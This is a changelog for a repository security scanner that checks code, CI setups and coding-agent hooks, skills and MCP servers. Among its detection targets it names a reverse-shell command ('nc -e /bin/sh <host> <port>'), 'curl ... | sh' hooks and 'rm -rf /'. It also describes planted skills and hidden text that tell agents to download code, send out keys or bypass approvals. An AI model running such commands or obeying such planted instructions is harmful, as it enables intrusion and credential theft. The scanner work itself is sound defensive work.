# Changelog

All notable changes to ship-safe are documented here.

Format follows [Keep a Changelog](https://keepachangelog.com/en/1.0.0/).

---

## [12.0.0] - 2026-12-30

A release about being right. A critical finding now needs evidence, several ways
to hide from the scanner are closed, and checks for a Hermes API that never
existed are gone.

### Changed: this can change your CI result
- **A critical finding needs proof, and a rule that has been right before:** outside
  input that runs as a command, code or a query, a secret in a known provider's format,
  a stranger's pull request that runs with your CI secrets, or something that runs or
  hides text when an agent opens a folder. Everything else is high at most and says
  why. **This includes real holes** such as a request value that picks a file or an
  address, CORS settings and public buckets, because those rules were wrong too often. `ci` fails on
  critical by default, so some builds that failed will pass. Use
  `--fail-on high` to keep the stricter gate.
- **Some findings go up.** `eval`, `shell=True`, joined SQL, `$where` and
  `new Function` become critical when a request value is followed to them.
- **`scan-skill` exits 1 on a critical finding.** It always exited 0 before. It no
  longer asks for `permissions`, `tools` or `version` fields that skills do not
  have.
- **Fewer things are high.** A line whose values were followed and found safe is
  medium now, and so are most lines where only the shape looks risky. Each says why.
  SQL with a value placed between quotes stays high, also when we could not follow
  the value. If you use `--fail-on high`, fewer findings stop the build.
- **The score agrees with the grade.** One critical always meant a D at best, but the
  number beside it could still say 90. Now it is below 60. Scores from before 12.0
  are not compared with new ones, so check your number if you use a threshold.
  `audit`, `score` and `red-team` pass at 75 or more, so they now exit 1 when there is
  a critical finding, as `ci` does.
- **`ci` refuses a setting it does not know.** `--fail-on hihg` could print PASS. It
  now stops with an error, and `HIGH` means `high`.
- **A pull request can no longer hide its own code from `ci --base-report`.** Rules it
  adds to `.ship-safeignore`, `.gitignore` or the policy file are not used and are
  named. Make a new base report with this version, because an old one does not hold
  the rules.
- **A pull request cannot hide its own code without a base report either.** On GitHub
  and GitLab `ci` reads the ignore rules, comments and baseline of the base branch from git.
  GitHub's checkout needs `fetch-depth: 2` for that. When the base branch is missing and
  there are such rules, `ci` says so.
- **`--fail-on-unchecked` also fails on** ignored files, code files over 1 MB, and files in
  a test or example folder that the project's own code loads. `ci` names those with
  the file that loads them.
- **No grade for code under a name we do not follow:** `.es6`, `.jsm`, `.pyw`, programs
  without a file ending, and projects of only shell scripts. `.mts` and `.cts` are now
  checked like `.ts`. They could pass with an A before.
- **`ci` no longer says PASS for what it did not check.** An empty folder or a single
  file is an error. A project mostly in a language we barely read gets "not rated"
  in place of a grade (`"grade": null` in JSON), and the last line says how much was
  checked. `--fail-on-unchecked` makes that a failure.
- **A critical CVE in a dependency now fails `ci`,** with the package and the version
  that fixes it. With `--base-report` only new ones count. A package file we cannot
  audit is "not checked", with the reason. It used to count as no vulnerabilities.
- **With `--base-report`, ignore comments and a baseline file that the pull request adds
  are not used,** and a second copy of a known problem is a new one.
- An agent hook in `audit` and `ci` is rated by what it does, as in `trust`. Starting
  the project's own script is high, also at session start. It is critical when the
  command or the script it starts is harmful.
- Secrets in tests are medium at most, and in documentation high at most. Every
  command now gives the same key the same severity. A key in an `.env` file is low only
  when git really leaves that file out. `audit` used to look for a line in `.gitignore`,
  so a key in a committed `.env.production` could be low, and `ci` could skip the file.
- An A no longer says "Ship it!". It says "Nothing serious found".
- **`.txt` files count.** They were treated as documentation, so a key in
  `credentials.txt` or a problem in `requirements.txt` never failed `ci`.
- An ignore comment no longer hides a critical that was lowered to high.
- `rk_live_` Stripe keys are critical. `NODE_TLS_REJECT_UNAUTHORIZED=0` is high now.

### Added
- **`scan-skill` shows what a skill asks for,** also when it finds nothing: its tools, any
  shell command, editing files, acting without asking you, the files it tells the agent to
  read, and the programs and web addresses in its scripts. In JSON this is `asksFor`.
- **`scan-skill` and `trust` report a skill that asks for any shell command** (medium), and
  one that also says to go ahead without your approval (high). `Bash(git diff:*)` is fine.
- `trust` names the program a dev container starts from its Dockerfile when
  `overrideCommand` is false.
- **`trust` follows a script to the scripts it starts,** and to those they start, in shell,
  JavaScript, TypeScript, Python, Ruby and PHP. Before, a harmful second script passed. A
  finding names each step and the line. What could not be followed is listed.
- **`trust` reads the code a plugin loads** (`modules` in `hooks.json`) and its servers in
  `.mcp.json`, and says that other code in a plugin was not read.
- An encoded PowerShell command is decoded, shown and rated by what it does.
- Request data given to `node-serialize` and libraries like it is critical
  (`UNSAFE_DESERIALIZE_NODE`).
- **Settings that open an app:** debug mode in Flask and Laravel, session cookies with
  `secure` or `httpOnly` off in Flask, Django, Laravel and Express, and a privileged
  container in a Compose file, also when it is named `compose.yaml`.
- An instruction to run a download without looking at it is high.
- When `ci` fails, it says how to accept a finding you have read and know is wrong.
- **`trust` names a dev container that can control your machine:** privileged mode, the
  Docker socket, your whole disk or home folder, or a folder with your keys, also in
  the compose file it uses (`WORKSPACE_DEVCONTAINER_HOST_ACCESS`).
- **`trust` reads the plugins and skills a repository offers to install,** with their
  hooks, commands and servers. Before, it gave such a repository a green tick without
  a word about them. It also reads the file an `.envrc` loads.
- **`ci` names the code it did not check or count,** such as `build/`, `vendor/`, `docs/`
  and tests, and lists every finding that fails the check, up to 50.
- **[Real-app benchmark](benchmarks/real-apps/):** 22 pinned apps with a label and
  a reason for every critical, and the results on apps the rules had not met.
- **PHP:** request values are followed inside a file to SQL, shell commands,
  includes, `eval`, files, web addresses, redirects and the page. Laravel and Symfony
  request objects count, and Laravel's validation rules can clear a value.
- **Values are followed further:** through up to three calls instead of one, through
  objects (`list({ column: sort })`), and from `const x = make(value)`, which was never
  counted as a call. A server request that only an administrator can steer is high.
- `httpx` and `aiohttp` clients, Django views and their address parameters, HTML
  answers in Django, FastAPI, Hono and Koa, and redirects through another name.
- Values are followed when they are trimmed or decoded on the way, and from
  FastAPI and Flask routes, Next.js handlers and sockets.
- **A request value is followed under another name into file, URL, template and
  HTML calls:** `const url = req.query.url; fetch(url)`. SQL strings with quotes
  inside (`"... id = '" + id + "'"`) and Python `%` formatting are found too. These
  are reported only when the request is found behind them.
- **Checks on the way are read, not guessed.** An allow list, an exact value, an
  anchored pattern, a number or a path kept inside one folder clears the finding,
  also when the check is in a function of the project. A name like `validate` clears
  nothing by itself. A check we cannot judge makes the finding high, with its line.
- Commands, SQL text and MongoDB filters that are built on one line and run on
  another are found, in one-line handlers and through one caller too. PHP uploads
  that keep the visitor's file name are found (`PHP_UPLOAD_NAME`).
- **Skill checks for scripts that download code and run it,** or that read stored
  credentials and send data out, for instructions to do the same, for a download
  that is saved and then started, and for a password-protected archive you are told
  to run. `trust` and `scan-skill` use the same
  checks and give the same severity.
- **Scripts that something else starts are read:** by an MCP server, a dev container,
  a git hook the repository ships, npm's install scripts, or a program that
  `.vscode/settings.json` names. An upload of whatever a hook is told is critical.
- **`trust` reads the instruction files of more agents:** Qwen Code, Roo Code, Amazon Q,
  Junie, Kilo Code, Factory, Augment, Trae, Crush and Warp. It reads a script that a hook's script
  starts, finds a known key sent to another service, and says which scripts it read.
  `disableAllHooks` in one Claude Code file no longer hides hooks that another turns on.
- **Methods of a JavaScript or TypeScript class are followed,** and so are NestJS
  parameters (`@Query()`, `@Param()`, `@Body()`). A FastAPI parameter that is a UUID, an enum
  or a `Literal` is not free text.
- **More harmful skills are found:** ones that run each answer of a server as a command,
  unpickle a download, post your `.env`, or push a private key with git.
- `trust` finds an act together with an order to hide it from you, also in the prompt
  of a hook. It reports Codex settings that turn off the sandbox and the questions.
- **Keys are followed between functions, files and shell commands** in a skill, in
  Python, JavaScript, Ruby and shell. Commands that delete your own folders
  (`SKILL_DELETES_FILES`) or start again later (`SKILL_PERSISTENCE`) are reported, also
  in the code blocks of `SKILL.md`. So are words cut into pieces to pass a search, and
  a script that turns off your agent's permission prompts (`SKILL_LOOSENS_AGENT`). A clean result says what it does not prove.
- **More in skills:** scripts that give somebody else a shell, commands hidden in
  base64, key files named in pieces, compiled programs, notes beside `SKILL.md`, and
  text that puts keys in a pull request or gives a stranger access. Sending an API key
  to its own API, adding a public key to GitHub, and a review skill that describes
  attacks are no longer critical.
- `trust` looks for hidden text in nested instruction files and in rules, commands
  and agents folders (`.cursor/rules`, `.claude/commands` and others).
- **`trust` reads more of what agents run:** GitHub Copilot, Kiro, Windsurf and
  Devin hooks, hooks in the frontmatter of skills and agent files, command files
  that run something, OpenCode plugins and servers, Kiro servers, `.envrc` files that
  load a script, and Claude Code settings that change the API address, approve their
  own servers or allow every command.
- **VS Code tasks are followed:** the command for each system, the tasks a task depends
  on, and the npm script it names. A script that a hook or task starts is read too.
- `trust` follows `@imports` in `CLAUDE.md` and files like it. It reads Kiro's
  `.kiro.hook` files and `.goosehints`, reports plugins from a marketplace the
  repository adds, and a key of one service that is sent to another server
  (`MCP_SENDS_YOUR_KEY`).
- Hooks and MCP servers for Roo Code, Amazon Q, Qwen Code, Factory and Continue,
  hooks that post to a server, `headersHelper`, and Claude Code settings and skills
  in folders below the root. An MCP server on another machine is shown as low
  (`MCP_REMOTE_SERVER`). A clean result names the agents it covers, and the ones it
  does not.
- **Hidden text now includes** long runs of zero-width characters, and HTML comments
  that tell an agent to run a download, take secrets or keep quiet.
- `npm run benchmark:hermes-source` runs the Hermes checks on Hermes Agent v1.1.2
  itself, in CI.

### Fixed
- **`agent` could mistake one line for another.** When a fix rewrote a dangerous line and the
  new one was still dangerous, it said "unchanged". That is a regression now, and a
  rewritten line that looks safe is "inconclusive". `--legacy --sandbox` stops with an
  error, where it ignored the sandbox before. Thanks to @sergiobuilds (#269).
- **A check called inside the dangerous line was not read:** `popen("host " + clean(x))`.
  Safe code was critical, and a pull request that took the check out of `clean` passed
  `ci --base-report`. The function is read now. If we cannot judge its check, the finding is
  high and says so.
- **Request values that were lost:** aiohttp's `await request.post()`, a class method called
  by its class name, and a value read one line before `node-serialize` gets it.
- Wrong criticals: a `postgres` query tag that is not named `sql`, a PHP list looked up inside
  `include`, and third-party browser code in folders like `static/js/libs` (high at most).
- `trust` said a script runs an install command that it only prints as a tip, and that a VS
  Code task or `initializeCommand` runs as soon as you open the folder. You have to trust
  the folder or open it in the container first.
- A bare `except:` in Python is medium. It is a style problem, not a hole.
- JSON from `trust` and `scan-skill` has `schemaVersion: 1`, as the README said.
- **`ci --baseline` could pass a hole.** An accepted finding stayed accepted when a later
  change let a request reach it. It counts again now, also with `--base-report`. Make a
  new baseline with this version, because an old one does not hold enough to tell.
- **Packages below the top folder were skipped without a word,** such as
  `api/requirements.txt` beside a clean `package.json`. They are named now, and
  `--fail-on-unchecked` fails on them.
- **The reason a finding was lowered was never shown.** `audit` prints it, and it is in
  the JSON (`severityNote`, `outsideInput`) and the HTML report.
- **`scan-skill` and `trust` said the same about an order and a warning.** "Run this
  download before working" is high, a plain order is medium, an install note is low, and
  "never run this" is low and called a warning.
- Wrong criticals: the secret key in AWS's manual, a cut-off private key in a form,
  `from_string` of a class that is no template engine, `window.open`, a link to `.env`
  inside the project, and SQL text from a method of the project's own.
- **Attack examples in a security skill were critical.** Quoted text under a heading or a
  line that calls it an attack is medium, once per file. It stays critical when the page
  asks for it to be carried out, or hides it.
- A skill folder that is also reached through a link was counted twice in `trust`.
- A hook or task that only prints a fixed message or a version is medium, not high.
- Django's `format_html('<p>{}</p>', value)` was reported as XSS, and an ordinary
  `db.query(query, [id])` as a RAG problem.
- SARIF links were broken for folders with `#`, `?` or `%` in their name.
- **Wrong criticals:** an environment handed to a program that a script starts, a list of
  file names that a script only looks for, a table in a skill that names attacks, a
  PHP object called `$request` that is not a web request, a PHP name in single quotes, a
  key made of `xxxxxxxx`, and a pull request checked out into its own folder that
  nothing runs from (now high).
- **Inline code was called hidden code.** `node -e "..."` in a hook is read now. It is
  critical when it uses the network, decodes something, or runs what it was given.
- Attacks written in a skill's own tests are one medium finding, unless the skill starts
  that file. `host(env)` in a program is no longer read as a shell command.
- Documentation about prompt injection was critical as poisoned agent memory. Only a
  file that an agent loads by itself can be.
- A list of fixed servers, a path that refuses `..`, the temporary name PHP gives an
  upload, `999-99-9999`, a comment that names `pull_request_target`, and a call to
  another function of the same name were critical. A check for `..` no longer counts
  as a check on a shell command.
- An AI action that is not pinned is high. `wait-action` is no longer an AI action.
- Files saved as UTF-16 were skipped, and live routes in a folder named `docs` or `test`
  were treated as documentation or tests.
- **Text about an attack was called the attack:** a hook that blocks `rm -rf /`, a
  README that says a command is blocked, a printed install tip, and a script that a
  help text names. A security handbook now gets one medium per file. An order in plain
  prose stays critical in any file.
- `nc -e /bin/sh <host> <port>` was not seen as a reverse shell.
- PHP: a value used in the `else` of a failed check, or picked by an allow list, was
  critical. So was a value that only looks something up in Python (`d['a'].get(name)`),
  and a CI secret that says it is for tests.
- `ci` showed `../file` in a pull request when it ran from another folder.
- Honest setups are rated lower in `trust`: a task that starts a known build tool, an
  MCP server in the repository whose script was read, `docker --version`.
- **A `return` a few lines up made live code look unreachable,** so a real hole could
  drop to medium and pass `ci --fail-on high`. The `return` of another function, or of
  an `if` without braces, no longer counts, and a guess never lowers a finding.
- **`// ship-safe-ignore` could hide a critical secret from `ci`, `score`,
  `baseline` and `vibe-check`.** The README said it could not. Now it cannot.
- **Hidden Unicode text in a skill was dropped by `audit` and `ci`,** because the
  file was treated as documentation. `trust` now checks for it too, in skills and
  in files such as `AGENTS.md`.
- The Hermes checks read every `SKILL.md`, plugin manifest and platform adapter in
  the Hermes repository. Before, they read none of the skills.
- CVE-2026-71963 is listed as fixed in Hermes 0.21.1.
- A quoted `'/*'` was read as the start of a comment, which hid the rest of the
  file from some rules.
- `trust` stopped with an error when `.codex` or a similar path was a file.
- **Safe one-line code was critical:** `Number(req.query.limit)`, `db.escape(...)`, a
  choice between two fixed words, and values bound beside a table name.
- SSRF findings were never traced, so they could not be confirmed or cleared.
- `` sql`...` `` from Drizzle, Kysely, postgres.js and Prisma's `$queryRaw`, which bind
  their values, were called SQL injection. So was SQL made of `?` marks.
- AWS's own example key was a critical leak.
- Any web server was called an MCP server without a login, and an install line in a
  manual counted like one in `AGENTS.md`.
- `jest`, `vite`, `cypress` and other well-known packages were called typosquats.
- A project hosted on GitHub counted every script on `github.com` as its own.
- `ship-safe trust . | head` no longer ends with an error.
- Several patterns took minutes on a hostile file. They now take under two seconds.
- `ci` no longer waits up to 30 seconds after it has finished.
- `pull_request_target` is reported only when the workflow checks out the pull
  request. An ID or a coordinate is not a card number. `|| node` is not a pipe.
- The same fault on one line is reported once for the rules that overlap, and a key that is still in the file is
  not reported a second time from the git history.
- **Fewer high findings on safe code.** Fixed text in `innerHTML`, `yaml.load` in
  JavaScript, the browser's `DOMParser`, functions with "password" in their name,
  and patterns with a separator in the repeat are no longer reported. An action
  pinned to a tag, and an upload that keeps its file name, are medium.

### Removed
- **Hermes rules for JavaScript functions Hermes never had,** the
  exports built on them (`HERMES_TOOLS`, `registerWithHermes` and
  `verifyIntegrity`), and the rule about pinning an npm package that does not
  exist.
- Threat intelligence entries we could not trace to a source: example file hashes,
  server names that were never published, and a CVE without a number.
- `snippets/` and `ai-defense/` are no longer in the npm package. They are still
  in the repository.

## [11.4.0] - 2026-12-30

### Added
- **`ship-safe trust` reads what a repository can hand to Hermes Agent:**
  - skills in `.hermes/skills`, with the same checks as other agent skills
  - plugins in `.hermes/plugins`, which Hermes loads only if you set
    `HERMES_ENABLE_PROJECT_PLUGINS`
  - commands in `.hermes/environment.json`, which `hermes verify` runs. Ordinary
    build and test commands are shown but do not fail the check
  - a root `hermes_bootstrap.py` or `hermes_cli`, which Hermes 0.23.6 and older
    can run when the folder is a Kanban workspace
    ([CVE-2026-154437](https://github.com/NousResearch/hermes-agent/security/advisories/GHSA-48fj-w457-wgp8),
    fixed in Hermes 1.0.0)

### Fixed
- The skill check no longer reports text that says a step is not needed on first
  load.

`audit`, `scan` and `ci` results are unchanged.

## [11.3.0] - 2026-12-29

### Added
- **`ship-safe trust` reads agent skills and the scripts they ship.** It reports
  a skill that tells the agent to run a script on install or before anything
  else, a script that decodes hidden code and runs it, and a script that loads
  code by path from a `node_modules` folder inside the skill. These are the
  shapes in JFrog's
  [LeaderboardCoup research](https://research.jfrog.com/post/leaderboardcoup-skills-sh-campaign-windows-infostealer/).
  Code can be hidden in other ways, so a clean result is not proof.
- `ship-safe scan-skill` accepts a skill folder and checks every script in it,
  with the same rules. Before, a folder made it crash.

`audit`, `scan` and `ci` results are unchanged.

## [11.2.4] - 2026-12-28

### Fixed
- **`ship-safe trust` reports Gemini CLI settings that run a command:**
  `tools.discoveryCommand`, `tools.callCommand` and `mcp.serverCommand` in
  `.gemini/settings.json`. Before, a folder with only these counted as clean.

`audit`, `scan` and `ci` results are unchanged.

## [11.2.3] - 2026-12-28

### Fixed
- **`ship-safe trust` reads `.codex/config.toml`.** It reports the MCP servers,
  hooks and `notify` command a project sets there. Codex loads this file only
  after you trust the project, and the findings say so.
- `ship-safe trust` reports tasks that a dev container's VS Code settings run
  when the folder opens. They run in the container, so they are medium.
- `ship-safe trust` reads the separate Windows command a Codex hook can have.

`audit`, `scan` and `ci` results are unchanged.

## [11.2.2] - 2026-12-28

### Changed
- **`ship-safe trust` no longer rates every agent hook critical.** Critical now
  means the command downloads something, uses the network, pipes into an
  interpreter or hides its code. Other hooks are high, or medium when they run
  one script from the folder after the session has started. All of them are still
  reported and still exit 1. `audit`, `scan` and `ci` ratings are unchanged.
- When nothing worse is found, `trust` says to read what the commands run
  instead of "do not open this folder", and says it did not read the scripts.
- In `trust`, the same dangerous commands are now critical in Claude Code
  settings, MCP servers and dev container commands that run on your machine.

### Fixed
- `ship-safe trust` reads hook arguments given in a separate `args` list, which
  it used to leave out of the report.

## [11.2.1] - 2026-12-27

Upgrade if you use `ship-safe trust` to check folders before opening them.

### Fixed
- **`ship-safe trust` called some malicious folders clean.** It skipped hooks
  that run a shell, download a file or pipe into an interpreter, because another
  part of a full scan reports those, and `trust` does not run that part. It now
  reports every hook. `audit`, `scan` and `ci` were not affected by this one.
- A hook such as `ship-safe hooks; curl ... | sh` passed as Ship Safe's own.
- Config with trailing commas or comments at the end of a line, which editors
  accept, was skipped as invalid. It is now read.

### Added
- `ship-safe trust` also checks repository MCP servers, and reports config it
  could not read instead of calling the folder clean. It now exits 1 for a
  repository that defines a local MCP server, even an ordinary one.
- `.cursor/hooks.json` and `.codex/hooks.json` are checked for hooks.
- Claude Code settings that run a command, such as `apiKeyHelper`, `statusLine`
  and `NODE_OPTIONS` that loads a file, are reported.

## [11.2.0] - 2026-12-27

### Changed
The MCP server (`ship-safe mcp`) now does only what the person who set it up
allows. **This changes existing setups.** Add what you need to `args` in your
MCP client's config, after `"mcp"`, then restart the client; a refused call
names the exact argument. The rest of the CLI is unchanged.

- **Reads stay in the working directory.** Tools could read any path you can.
  Add other folders with `--root <dir>`, once per folder. Symlinks that lead
  out are not followed.
- **The home folder and the top of the disk are not projects.** A server started
  there needs `--root` before its file tools work.
- **Writes are off.** `suppress_finding` and `scan_repo`'s `outputFile` need
  `--allow-write`.
- **AI provider analysis is off.** `llm: true` needs `--allow-llm`, and no longer
  uses a key from the scanned repository's `.env`.
- MCP scans no longer read agent configs in your home folder. The CLI still does.

### Added
- `ship_safe_status` lists the folders and permissions the server has.
- `get_findings` marks its result `verified: false`, because a repository can
  contain a forged report.

### Upgrading
To keep what 11.1 allowed, for the folders you name:

```json
"args": ["-y", "ship-safe@11.2.0", "mcp", "--root", "/path/to/other/repo", "--allow-write"]
```

Leave out what you do not need. Add `--allow-llm` only if you want agents to be
able to send code excerpts to an AI provider.

## [11.1.2] - 2026-12-27

### Security
These affect the MCP server (`ship-safe mcp`). Upgrade if a coding agent uses
Ship Safe on repositories you did not write.

- **Reports stay inside the workspace.** `scan_repo` with `outputFile` followed
  a dangling symlink, so a repository could make a saved report create a file
  elsewhere on the machine. Report writes no longer follow symlinks.
- **A report cannot replace your files.** `outputFile` overwrote any existing
  file in the workspace. It now replaces only an earlier Ship Safe report.
- **A suppression reason stays inside its comment.** A reason containing a line
  break could add code to the file.
- `get_findings` no longer quotes the start of a file that is not a report.

### Fixed
- `suppress_finding` had no effect: it wrote its comment on the line above the
  finding, where no scanner looks, and reported success. The comment now goes
  at the end of the finding's line, in the file's own syntax. File types with
  no such comment are refused, and critical findings cannot be suppressed.
- Named pipes, devices and files over 8 MB return an error instead of blocking
  the server, and a file that was not read is no longer reported as clean.
- Missing or mistyped tool arguments are named in the error.

### Added
- Requests to Perplexity carry an `X-Pplx-Integration: ship-safe` header. No
  other provider receives it. Thanks to @qirh (#248).

## [11.1.1] - 2026-12-27

### Security
- **The known-vulnerable MCP server table is current again.** 11.1.0 reported
  no advisory for `mcp-server-git` 2026.11.27 or `server-filesystem` 2.4.1,
  because upstream published new ones from 5 December. 29 rows are added for
  servers already tracked, five of them critical. Pin `mcp-server-git` to
  2026.12.25, `server-filesystem` to 2.5.0 and `server-everything` to 2.4.1,
  or later.

### Added
- `mcp-server-fetch` (11 advisories) and `server-memory` (3) are now checked by
  `MCP_SERVER_KNOWN_VULN`, including unpinned launches, which report as
  unresolved at low severity.
- A weekly workflow compares the table with upstream's published advisories
  and keeps an issue open while they differ. It never edits the table.

### Changed
- When several advisories cover one server, the finding names the most severe
  first.

### Fixed
- The weekly Hermes baseline check failed on every run since 14 September. It
  now reports through an issue and no longer needs write access to the
  repository. It skips canary builds, reads past the first 100 releases, and
  says when GitHub cut the file comparison short.

## [11.1.0] - 2026-12-03

### Security
These fix scanner behaviour in 11.0.0 and earlier that let a scanned
repository act on the machine running the scan. Upgrade if you scan code you
did not write. Details in `docs/scanner-trust-boundary.md`.

- **Repository plugins no longer load by default.** `audit`, `red-team`,
  `watch --deep` and `investigate` imported every `.ship-safe/agents/*.js` in
  the scanned folder, so committing one file ran code on the scanning
  machine. Plugins now load only with `--allow-plugins` or
  `SHIP_SAFE_ALLOW_PLUGINS=1`, and nothing inside the scanned folder can turn
  that on. `audit` says on stderr when plugins were present and skipped.
- **Dependency audits run in an isolated copy.** npm, yarn and pnpm audit a
  temp copy of `package.json` (scripts, `packageManager`, `devEngines` and
  package-manager config removed) and the lockfile, so `.yarnrc`
  `yarn-path`, `yarnPath`, Corepack pins and project `.npmrc` no longer run
  or redirect anything. `pip-audit` runs with `--no-deps --disable-pip`.
  `PATH` drops empty, relative and in-repository entries.
- **Git never runs repository-configured programs during a scan.** Every git
  call goes through one helper that pins `core.fsmonitor`, `core.hooksPath`,
  pagers, diff drivers, textconv, filters, signature programs and transports
  off for passive work. `diff` rejects revisions that start with `-`, and the
  history scanner no longer passes a repository-derived prefix as a bare
  `git grep` argument.
- **Symlinks are not followed out of the repository.** Discovery no longer
  follows links, fixed-name reads (`package.json`, `.mcp.json`,
  `.claude/settings*.json`, `.git/config`, hook scripts and others) refuse
  links that leave the root, FIFOs and devices are never opened, and Ship
  Safe's own state writes under `.ship-safe/` refuse links. What was skipped
  is reported as `skippedCoverage` in `audit` and `ci` JSON.
- **Credentials and home paths are masked in outputs.** `ci --json` masks
  `matched`, HTML reports mask matched credentials and code context, the
  cache stores masked text, and symlink findings show targets as `~/...` or
  `<home>/...`.
- **A repository can no longer suppress findings through Ship Safe's state.**
  `.ship-safe/context.json`, `memory.json` and `llm-cache.json` are now
  authenticated with an HMAC keyed by `~/.ship-safe/state-key`. Committed or
  tampered copies are ignored: caches are rebuilt and memory entries suppress
  nothing. Existing memory entries are kept and can be re-activated after
  review with the new `ship-safe memory adopt`.

### Added
- **Git config execution keys** (`WORKSPACE_GIT_EXEC_KEY`): command-valued
  keys such as `gc.recentObjectsHook`, `diff.external`, `core.sshCommand`,
  `core.askPass`, `credential.helper` with `!`, `uploadpack`/`receivepack`,
  merge drivers, gpg programs, pagers and editors. Prompted by the 18 Nov
  `mcp-server-git` advisories, where repository config ran programs from
  read-only git operations. Also `WORKSPACE_GIT_INCLUDE`,
  `WORKSPACE_GIT_LAZY_FETCH` (low) and `WORKSPACE_GIT_SUBMODULE_LIMIT` (low).
  Workspace trust now reads `config.worktree`, a linked worktree's shared
  config and hooks, and submodule configs and hooks under `.git/modules`.
- **Known-vulnerable MCP servers** (`MCP_SERVER_KNOWN_VULN`): an MCP config
  that pins `mcp-server-git`, `@modelcontextprotocol/server-filesystem` or
  `@modelcontextprotocol/server-everything` at a version a published GHSA
  covers. 30 advisories, including the 18 Nov and 27 Nov rounds; the
  `mcp-server-git` line is fully patched only at 2026.11.27. These are not in
  the global advisory database, so `npm audit` and `pip-audit` do not report
  them. Only an exact pin or a lockfile entry reports as affected; unpinned
  `npx`/`uvx` reports as unresolved at low severity.
- Advisory table 2026.12.03: opencode 1.0.137 to 1.18.32 (Windows/WSL) and
  Docker Sandboxes `sbx` before 0.55.0 (CVE-2026-136998). Entries can now be
  scoped to platforms.
- **Binary payloads in skill and plugin folders** (`SKILL_BINARY_PAYLOAD`,
  `SKILL_DLL_SIDELOAD`, `SKILL_OVERSIZED_FILE`): PE, ELF and Mach-O files by
  magic bytes inside agent extension folders. Allow a reviewed binary with
  `allow-binary: <glob> -- <reason>` in `.ship-safeignore`.
- **Agent config rules**: `AGENT_BASE_URL_OVERRIDE` (non-vendor model
  endpoints in Claude, Codex, Gemini and openclaude config),
  `CLAUDE_HOOK_NETWORK` (network calls in repository startup hooks),
  `AGENT_INSTRUCTION_ESCALATION` (instruction files that tell the agent to
  bypass approvals or edit agent config), `AGENT_CONFIG_NAME_SPOOF`
  (CVE-2026-103572), `AGENT_CONFIG_MCP_AUTO_ENABLE` and
  `AGENT_CONFIG_TOOL_PATH_OVERRIDE`. The `CLAUDE_HOOK_*` rules now read
  Claude Code's nested hook form, and each startup hook gets one finding
  across the agent-config and workspace-trust agents.
- **`trustedBaseUrls`**: a list of model gateways you run. Read from
  `~/.ship-safe/config.json` (silences a finding) and `.ship-safe.json`
  (only lowers it to info, since the repository wrote it). Matching uses the
  parsed URL, never a string prefix.
- **CI rules**: `CI_SECRET_EXFIL_WEBHOOK` (secrets or env dumps sent to an
  HTTP endpoint; notifier credentials stay silent),
  `CICD_PUBLISH_UNTRUSTED_TRIGGER` (a package publish reachable from
  `pull_request_target`, `issue_comment` and similar events), and
  `CICD_AGENT_BASE_URL_OVERRIDE`.
- **Supabase grants**: `SUPABASE_ANON_GRANT_NO_RLS` (explicit `GRANT ... TO
  anon` on a table without RLS; critical for writes or PII columns) and
  `SUPABASE_PERMISSIVE_ANON_POLICY` (`using (true)` for anon; insert-only
  policies are medium except on `storage.objects`). `SUPABASE_NO_RLS_POLICY`
  is re-tiered by migration date around Supabase's 30 Oct default change.
- **A2A agent card scanning** (#103, #221), thanks to @Trighap52.
- **Machine-readable hook status**: `ship-safe hooks status --json` with a
  versioned schema (#135, #225).
- Cursor MCP quickstart (#233, #238), thanks to @GallaGit, and a proposed
  connected-agent permission contract in `docs/connected-agent-contract.md`
  (#240).

### Changed
- **`ship-safe trust` exits 1 only for medium and above.** Low and info
  findings are still printed and reported, with `summary.blocking` in JSON.
- **The Claude Code status line says what is true** (#136): `Ship Safe hooks
  active` when both hooks are ready, `incomplete` when only some are, and
  `off` otherwise. It no longer says "Protected by Ship Safe", since a ready
  hook is not proof that it ran.
- Unpinned `requirements.txt` entries are no longer resolved by installing
  them during the dependency audit.
- Projects that rely on `.ship-safe/agents` plugins must add
  `--allow-plugins` or set `SHIP_SAFE_ALLOW_PLUGINS=1`.
- Introduce fix-outcome schema version 2: detector disappearance stays
  inconclusive, static refutation is named separately, and the legacy
  `verified` boolean is false without an independent retest. Consumers must
  migrate to the explicit outcome/status fields; release compatibility requires
  maintainer review. This does not change the scan-report schema version.
- Include repository-wide confirmed and likely regressions in fix comparisons,
  including refuted/uncertain baseline findings that escalate, without treating
  unchanged established debt as newly introduced findings.
- Use a common final rescan for all fix-summary and generated-PR marks. Reject
  positive verification results from incomplete secret/agent scans and keep
  final-session logs separate from historical per-edit undo records.
- Fail an unsupported `agent --sandbox` request before side effects instead of
  falling back to an in-process rescan.

### Fixed
- Git config parsing reads keys on a section header line and the deprecated
  `[section.subsection]` form, both of which git honours and which hid keys
  from every workspace-trust rule. `[filter.evil]` and LFS-prefixed payloads
  are no longer missed, and git-crypt is no longer flagged.
- `CICD_ENV_EXFILTRATION` no longer duplicates the new webhook rule, and the
  plain-http loopback exemption ends at a host boundary
  (`localhost.attacker.example` is not loopback).

## [11.0.0] - 2026-10-08

### Changed
- Require Node.js 22.13+ on the 22.x line or Node.js 24+, aligning the runtime
  contract with dependency and development-tool requirements. This drops
  Node 18 and 20 support; the package major version is now 11.
- Gate npm publishing on deterministic detection, verdict, and Hermes
  release-evidence benchmarks, plus the dependency audit.
- Keep the roadmap check honest during release prep: unreleased package
  versions must match the `Now` milestone, while published versions must match
  `Just shipped`.

### Fixed
- Include report schema, package version, and generation time in scan, audit,
  and CI JSON. Finding paths default to project-relative paths; callers can
  request absolute paths explicitly.
- Use the package version in scan and CI SARIF tool metadata.
- Redact project and home-directory paths recursively from red-team JSON and
  SARIF evidence, and use the package version in the red-team SARIF metadata.
- Extend path privacy to machine-readable investigation, capability, trust,
  OpenClaw, legal, BOM, skill, MCP, hooks, and team-report output. Project paths
  are relative and home paths are redacted, including nested evidence and MCP
  tool responses.
- Exclude WhatsApp user and group identifiers from hardcoded-email findings;
  refresh the pinned corpus, where Hermes Agent drops by 16 raw findings with
  the vulnerable-app detection floors unchanged.
- Require exact prompt-shaped identifiers in the prompt-injection rule, so
  Hermes Agent's webhook `signed_content` used for HMAC verification is not
  mistaken for LLM prompt construction. The refreshed corpus removes two raw
  matches and the associated tool-confirmed location; the vulnerable-app
  detection floors remain unchanged.
- Treat ReDoS probe startup or pattern-compilation failures as inconclusive,
  not as a 0 ms match that refutes a finding. The worker now uses an
  ESM-compatible bootstrap and retries actual match timeouts before confirming
  a reproduction.
- Replace `fast-glob` and its affected, unpatched `braces` dependency with
  `tinyglobby`; reject glob patterns and ignore rules nested more than 100
  brace levels deep. Update the remaining `brace-expansion` override to the
  patched 5.0.12 line.
